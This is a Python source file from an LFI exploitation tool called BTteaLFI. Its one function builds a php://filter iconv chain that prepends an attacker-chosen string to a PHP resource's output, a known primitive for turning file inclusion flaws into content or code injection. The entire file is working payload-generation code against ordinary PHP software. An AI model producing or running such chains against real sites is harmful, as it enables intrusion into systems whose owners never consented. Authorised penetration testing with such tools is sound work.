# BTteaLFI
# Copyright (C) 2024-2025 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

from base64 import b64encode


def build_iconv_chain(marker_string):
    """Build a php://filter iconv chain that prepends marker_string to the output."""
    b64_payload = b64encode(marker_string.encode('utf-8')).decode('utf-8').rstrip('=')
    filters = "convert.base64-encode|convert.base64-encode|convert.base64-encode|convert.iconv.utf-8.utf-7|"
    for c in reversed(b64_payload):
        hex_code = format(ord(c), 'x')
        with open(f'./data/iconv/{hex_code}') as f:
            filters += f.read() + '|'
        filters += 'convert.base64-decode|convert.base64-encode|'
    filters += 'convert.base64-decode'
    return f'php://filter/{filters}/resource='
